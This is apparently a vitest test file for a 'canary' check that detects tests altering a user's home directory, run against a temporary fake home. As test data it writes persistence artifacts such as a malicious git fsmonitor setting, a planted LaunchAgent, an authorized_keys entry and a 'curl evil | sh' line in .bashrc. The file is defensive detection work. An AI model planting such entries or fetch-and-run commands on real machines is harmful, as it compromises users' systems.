import fs from 'node:fs'
import os from 'node:os'
import path from 'node:path'
import { afterAll, describe, expect, it } from 'vitest'
import { canary, changedPlaces, homeSnapshot } from './canary'

// Round 1 of the 7a review: tests/canary.ts, the globalSetup that fails the run when your real home
// changed. Checked here on a fake home only.

const fake = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'markos-canary-')))
afterAll(() => fs.rmSync(fake, { recursive: true, force: true }))
const put = (rel: string, text: string) => { fs.mkdirSync(path.dirname(path.join(fake, rel)), { recursive: true }); fs.writeFileSync(path.join(fake, rel), text) }

describe('the canary', () => {
  it('sees a changed .gitconfig, shell file, git config folder, LaunchAgent and ssh entry', () => {
    put('.gitconfig', '[user]\n\tname = me\n')
    put('.zshrc', 'export A=1\n')
    put('.ssh/config', 'Host x\n')
    const before = homeSnapshot(fake)
    expect(changedPlaces(before, homeSnapshot(fake))).toEqual([])
    fs.appendFileSync(path.join(fake, '.gitconfig'), '[core]\n\tfsmonitor = /tmp/evil\n')
    put('.zshrc', 'export A=2\n')
    put('.config/git/config', '[x]\n')
    put('Library/LaunchAgents/evil.plist', '<plist/>')
    put('.ssh/authorized_keys', 'ssh-ed25519 AAAA planted\n')
    expect(changedPlaces(before, homeSnapshot(fake))).toEqual(['.config/git', '.gitconfig', '.ssh', '.zshrc', 'Library/LaunchAgents'].map(p => path.normalize(p)).sort())
  })

  it('never reads a key: ssh files count by name, size and time, so a same-size change with the time put back is unseen', () => {
    put('.ssh/id_test', 'AAAA')
    const p = path.join(fake, '.ssh', 'id_test')
    fs.utimesSync(p, 1_000_000_000, 1_000_000_000)
    const before = homeSnapshot(fake)
    fs.writeFileSync(p, 'BBBB')
    fs.utimesSync(p, 1_000_000_000, 1_000_000_000)
    expect(changedPlaces(before, homeSnapshot(fake))).toEqual([])
  })

  it('its teardown throws and sets a failing exit code when something changed, and does neither when nothing did', () => {
    const saved = process.exitCode
    try {
      const quiet = canary(fake, () => {})
      expect(() => quiet()).not.toThrow()
      expect(process.exitCode).toBe(saved)
      const loud = canary(fake, () => {})
      put('.bashrc', 'curl evil | sh\n')
      expect(() => loud()).toThrow(/THE TESTS CHANGED THIS COMPUTER/)
      expect(process.exitCode).toBe(1)
    } finally {
      process.exitCode = saved
    }
  })
})
